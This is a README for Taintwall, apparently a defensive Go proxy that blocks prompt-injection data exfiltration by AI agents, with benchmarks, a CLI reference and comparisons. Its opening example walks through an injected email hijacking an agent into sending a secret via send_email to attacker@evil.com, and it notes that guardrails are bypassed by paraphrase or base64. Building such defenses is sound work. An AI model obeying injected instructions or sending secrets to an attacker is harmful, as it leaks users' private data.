# Taintwall — Deterministic Runtime Firewall for AI Agents

[![Release](https://img.shields.io/badge/release-v0.5.0-0ea5e9)](https://github.com/Askeban/taintwall/releases/tag/v0.5.0)
[![License](https://img.shields.io/badge/license-Apache_2.0-10b981)](LICENSE)
[![Go](https://img.shields.io/badge/Go-1.26+-00add8)](src/go.mod)
[![AgentDojo ASR](https://img.shields.io/badge/AgentDojo_ASR-0.0%25_(0%2F41)-10b981)](#verified-benchmarks-agentdojo-v122)
[![Latency](https://img.shields.io/badge/p50_latency-0.25ms-0ea5e9)](#verified-benchmarks-agentdojo-v122)
[![Live Report](https://img.shields.io/badge/sample-Toxic--Flow%20Report-ef4444)](https://taintwall.vercel.app/sample-report.html)

**Stop prompt-injection data exfiltration and secret leaks in `<1ms` — without rewriting your agent SDK or trusting a second LLM to police the first.**

Swap two base URLs. Runs anywhere as a single static Go binary (`CGO_ENABLED=0`) in your VPC or locally. Start in 15-minute zero-block shadow mode (`observe` → `report` → `propose`).

---

## Why Taintwall?

Any production AI agent that **(1) reads untrusted data** (emails, tickets, web pages), **(2) accesses private records or secrets**, and **(3) can call external tools** (`send_email`, `send_money`, `post_webpage`) is one hidden prompt injection away from becoming an automated insider threat:

```text
1. Agent reads an external email containing a hidden prompt injection
2. Hijacked agent reads your internal secret (API key / IBAN / customer PII)
3. Attacker instructs agent to call send_email(to="attacker@evil.com", body=<secret>)
   ├── Without Taintwall:  Valid OAuth token → email sent → data stolen
   └── With Taintwall:     Raw secret swapped for «sec:h1» on wire + send_email BLOCKED (-32001) & STRIPPED from next LLM turn
```

- **Why LLM-as-a-Judge guardrails fail:** Probabilistic classifiers add `200–800ms` latency, burn extra tokens, and are routinely bypassed via paraphrasing, base64 encoding, or multi-turn tool chains.
- **Why RBAC / API gateways aren't enough:** Your agent *is* legitimately authorized to read files and send emails. Auth proves *who* called a tool — not whether it is *safe given what the agent just read*.
- **Compliance without SDK rewrites:** Emits EU AI Act Art. 12 tamper-evident SHA-256 hash-chained causal audit DAGs (`taintwall audit --verify`) and self-contained HTML/SVG Toxic-Flow reports.

### Use Taintwall If...
- Your agents read untrusted external content **and** hold access to private tools, databases, or API keys.
- You need deterministic exfiltration prevention at `<1ms` instead of slow, bypassable LLM-judge prompts.
- Your CISO or enterprise prospects require runtime enforcement and tamper-evident causal audit trails before approving production launch.
- *Not for:* Local laptop IDE `stdio` sandboxing or TLS-MITM forward proxying (see [v1 Scope](#v1-scope--known-limits)).

---

## How It Works

```text
[ Unmodified AI Agent (OpenAI / Anthropic / LangGraph / FastMCP) ]
   │  OPENAI_BASE_URL = http://127.0.0.1:8080/s/<session>/llm/openai/v1
   │  MCP_URL         = http://127.0.0.1:8080/s/<session>/mcp/<server>
   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│                       TAINTWALL (Single Go Binary)                         │
│                                                                            │
│  1. Tool Pinning       ──▶ SHA-256 rug-pull pinning + description scan     │
│  2. Taint Tracking     ──▶ Clean ──▶ Untrusted Input ──▶ Sensitive/Secret  │
│  3. Wire Secret Vault  ──▶ Swaps raw keys for «sec:<32-hex>» handles       │
│  4. Dual Enforcement   ──▶ Blocks MCP (-32001) + strips LLM tools[]        │
│  5. Causal Audit DAG   ──▶ SHA-256 hash-chained SQLite + OTLP + SVG Report │
└────────────────────────────────────────────────────────────────────────────┘
   │                                            │
   ▼                                            ▼
[ OpenAI / Anthropic / vLLM / LLM Router ]   [ Remote MCP / Veilgate ]
```

[![Live Toxic-Flow & Compliance Report](docs/assets/toxic-flow-preview.svg)](https://taintwall.vercel.app/sample-report.html)

*Click to open the [interactive Toxic-Flow & Compliance Report](https://taintwall.vercel.app/sample-report.html) generated from AgentDojo `v1.2.2`.*

---

## Try It in 60 Seconds

### 1. Offline 10-Second Attack Demo (Zero API Keys)
```bash
make build && make demo
```
Reproduces a full indirect prompt-injection attack locally: `observe` → `propose` → `enforce` → poisoned email → secret virtualized to `«sec:...»` → `send_email` blocked & stripped (`-32001 L0_LETHAL_TRIFECTA`) → verified causal audit tree.

### 2. 15-Minute Shadow Mode (Zero YAML, Zero Traffic Blocked)
Run passively first to map every tool, detect toxic flows, and auto-generate a least-privilege policy before blocking a single request:

```bash
# Local static binary
TAINTWALL_MCP_UPSTREAM="corp=http://127.0.0.1:9001/mcp" \
  ./taintwall observe --db /tmp/taintwall.db

# Or Docker Compose (zero local Go toolchain)
TAINTWALL_MCP_UPSTREAM="corp=http://host.docker.internal:9001/mcp" docker compose up
```

Point your agent at Taintwall, run ~10 tasks, and generate your report & pinned policy:
```bash
export OPENAI_BASE_URL="http://127.0.0.1:8080/s/dev/llm/openai/v1"
# Point MCP client to http://127.0.0.1:8080/s/dev/mcp/corp

./taintwall report  --db /tmp/taintwall.db --out toxic-flow-report.html
./taintwall propose --db /tmp/taintwall.db --out taintwall.pinned.yaml
```
Copy-paste guides: [OpenAI SDK](docs/quickstarts/openai.md) | [Anthropic SDK](docs/quickstarts/anthropic.md) | [LangGraph](docs/quickstarts/langgraph.md) | [Remote MCP](docs/quickstarts/remote-mcp.md) | [Kubernetes](deploy/k8s-deployment.yaml)

---

## Verified Benchmarks (AgentDojo `v1.2.2`)

Evaluated against [AgentDojo `v1.2.2`](eval/agentdojo/run_agentdojo.py) using local Ollama `gemma4:12b` with strict non-cheating Human-in-the-Loop (HITL) oracle verification (`0/949` malicious approvals):

| Configuration (`gemma4:12b`) | Autonomous Task Success | With Human Approval | Attack Success Rate (ASR) | Proxy Overhead (`p50` / `p99`) |
|---|---|---|---|---|
| **Undefended Baseline** (`97` benign / `949` attacks) | `79.4%` | — | `45.0%` (`427/949`) | `0 ms` |
| **Taintwall `v0.5.0` Per-Agent `medium`** (`targeted-82`) | **`43.9%`** *(18× vs v0.4)* | **`65.9%`** | **`0.0%` (`0/41`)** | **`0.25 ms` / `5 ms`** |
| **Taintwall `v0.5.0` Single `easy`** (`targeted-82`) | `26.8%` | **`70.7%`** | **`0.0%` (`0/41`)** | **`0.25 ms` / `5 ms`** |

- Reproducible offline regression harness (`make bench`): `0.10–0.30 ms` p95 proxy latency, `0.0000%` false-positive rate across 1,200 benign corpus lines ([raw AgentDojo report](docs/security/benchmarks/2026-12-14-agentdojo-gemma4.md) | [unit benchmark report](docs/security/benchmarks/slice4-benchmark-report.md)).

---

## Taintwall vs. Alternatives

| Capability | **Taintwall** | LLM-as-a-Judge Guardrails *(NeMo / Lakera / Guardrails AI)* | Standard API / MCP Gateways |
|---|---|---|---|
| **Exfil Defense Model** | Deterministic taint lattice + dual enforcement (MCP block + LLM `tools[]` strip) | Probabilistic text classifier (bypassable via paraphrase/encoding) | Static auth/RBAC only (blind to prompt-injection flow) |
| **Raw Secret Isolation** | Wire virtualization (`«sec:...»`) — LLM never sees raw keys | Regex redaction after model saw or leaked context | Pass-through |
| **Added Latency** | **`0.25 ms` p50 / `5 ms` p99** | `200–800 ms+` extra LLM/API round-trip + token cost | `1–5 ms` |
| **Rug-Pull Detection** | SHA-256 tool schema pinning + description poisoning scan | None | Partial / manual |
| **Compliance Proof** | EU AI Act Art. 12 SHA-256 hash-chained causal DAG + SVG report | Flat text logs | Access logs only |
| **Day-1 Rollout** | 15-min zero-block `observe` → auto-generated least-privilege YAML | SDK hooks + prompt/rule tuning | Manual config |

---

## Security Presets & CLI

Choose your strictness preset (`--preset easy|medium|hard`); full formal lattice semantics live in [docs/architecture/ifc/001-taint-lattice-and-presets.md](docs/architecture/ifc/001-taint-lattice-and-presets.md):

| Preset | Untrusted → Internal Write | Untrusted → External Egress | Secret / 3rd-Party / SSRF Flows |
|---|---|---|---|
| **`easy`** *(Advisory)* | Auto-allow | Allow user-prompted targets; step-up approval for others | **`DENY + STRIP`** (always hard-blocked) |
| **`medium`** *(Default)* | Allow user-prompted; step-up approval otherwise | Step-up approval for safe targets; **`DENY + STRIP`** for untrusted | **`DENY + STRIP`** (always hard-blocked) |
| **`hard`** *(Zero-Trust Lock)* | **`DENY + STRIP`** | **`DENY + STRIP`** | **`DENY + STRIP`** (always hard-blocked) |

*Headless agents (`hitl_enabled: false`) fail closed: all approval prompts automatically convert to `DENY + STRIP`.*

| Command | Purpose |
|---|---|
| `taintwall demo` | `<10s` offline Lethal Trifecta + opaque handle demo |
| `taintwall observe` | Passive shadow proxy; auto-pins tool hashes & records metadata-only traces |
| `taintwall report` | Generates self-contained static HTML/SVG **Toxic-Flow & Compliance Report** |
| `taintwall propose` | Generates least-privilege pinned `taintwall.yaml` (`--per-agent` workflow grants) |
| `taintwall serve` | Runs reverse proxy (`:8080`) + loopback API (`127.0.0.1:8081`) |
| `taintwall policy import` | Atomically hot-reloads agent scopes, pins, budgets, and CEL rules (`SIGHUP`) |
| `taintwall kill` | One-click emergency session/agent revocation clearing handles & pending approvals |
| `taintwall audit --verify` | Prints causal Decision-Reason trees & verifies SHA-256 hash chain integrity |

### v1 Scope & Known Limits
- **Built for deployed HTTP/SSE agents:** OpenAI `/v1/chat/completions`, Anthropic `/v1/messages`, OpenAI-compatible APIs (vLLM, Ollama, Qwen, OpenRouter), and Remote MCP (Streamable HTTP + Legacy SSE).
- **Out of v1 scope:** Local laptop IDE `stdio` wrappers, TLS MITM forward proxying, and OpenAI `/v1/responses` (fails closed with `HTTP 501` in `enforce` mode).
- **Zero raw secrets on disk:** SQLite WAL stores metadata only (hashes, arg keys, hostnames, causal rule IDs).

---

## Works Standalone. Stronger Together.

Deploy **Taintwall** alone in 15 minutes — zero external dependencies. When you're ready, snap in the other two single-binary Go proxies over one shared wire contract (`gw_tok`, `X-Session-ID`, `traceparent`, `X-Taint-State`):

| Layer | Project | What It Owns | Standalone Superpower |
|---|---|---|---|
| **Runtime IFC Firewall** | [**Taintwall**](https://github.com/Askeban/taintwall) *(this repo)* | Prompt-injection exfil defense & secret virtualization | `0.0%` AgentDojo ASR, `«sec:...»` wire handles, EU AI Act Art. 12 audit DAG |
| **Enterprise MCP Gateway** | [**Veilgate**](https://github.com/Askeban/veilgate-secure-gateway) | Zero-trust MCP auth, CEL RBAC & tool pinning | OIDC/SPIFFE mTLS, `1.1µs` CEL, `11,267 RPS`, HTTP/SSE/inline `stdio` |
| **LLM Cost & Residency Router** | [**LLM Router**](https://github.com/Askeban/llm-router-go) | Complexity routing, caching & taint-aware pinning | `37.5%` cost savings, `713ns/op` scorer, `15,075 RPS`, `0.15ms` cache |

```text
                    ┌──▶ [ LLM Router (Cost / Failover / Residency) ] ──▶ OpenAI / Anthropic / vLLM
[ AI Agent ] ──▶ [ Taintwall (Runtime IFC Firewall) ]
                    └──▶ [ Veilgate (MCP OIDC / SPIFFE / CEL RBAC) ]  ──▶ Corp & 3rd-Party MCP Servers
```

*Veilgate proves **who**; Taintwall proves **why**; LLM Router proves **where**.*

**How They Interoperate Out of the Box:**
- **With [Veilgate](https://github.com/Askeban/veilgate-secure-gateway):** Shares Mode B `gw_tok.<jwt>` (EdDSA/ES256 + `jti` replay cache), canonical 64-hex SHA-256 tool pins, `POST /internal/auth/resolve` role bridging, and `GET /internal/events/stream` live MCP DAG telemetry.
- **With [LLM Router](https://github.com/Askeban/llm-router-go):** Propagates `X-Taint-State`, `X-Session-ID`, and `traceparent` so `Sensitive` sessions auto-pin to private VPC/ZDR models while `Clean` turns route to fast, low-cost models.
- **Zero Lock-In:** Use 1, 2, or all 3 — every binary runs standalone in 15 minutes with zero shared database or control-plane daemon required.

---

## License
Apache License 2.0 — see [LICENSE](LICENSE).
